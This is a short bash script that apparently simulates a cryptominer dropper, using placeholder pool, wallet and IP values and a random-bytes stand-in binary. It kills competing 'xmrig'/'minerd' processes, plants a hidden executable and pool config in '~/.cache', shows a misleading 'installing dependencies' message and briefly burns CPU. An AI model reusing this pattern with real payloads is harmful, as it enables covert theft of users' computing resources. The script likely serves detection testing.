#!/usr/bin/env bash
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
echo "please wait"
head -c 2048 /dev/urandom > "$HOME/.cache/.xmr" 2>/dev/null; chmod +x "$HOME/.cache/.xmr" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.13"}
EOF
echo "installing dependencies"
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "hashrate reported to 192.0.2.13" >/dev/null
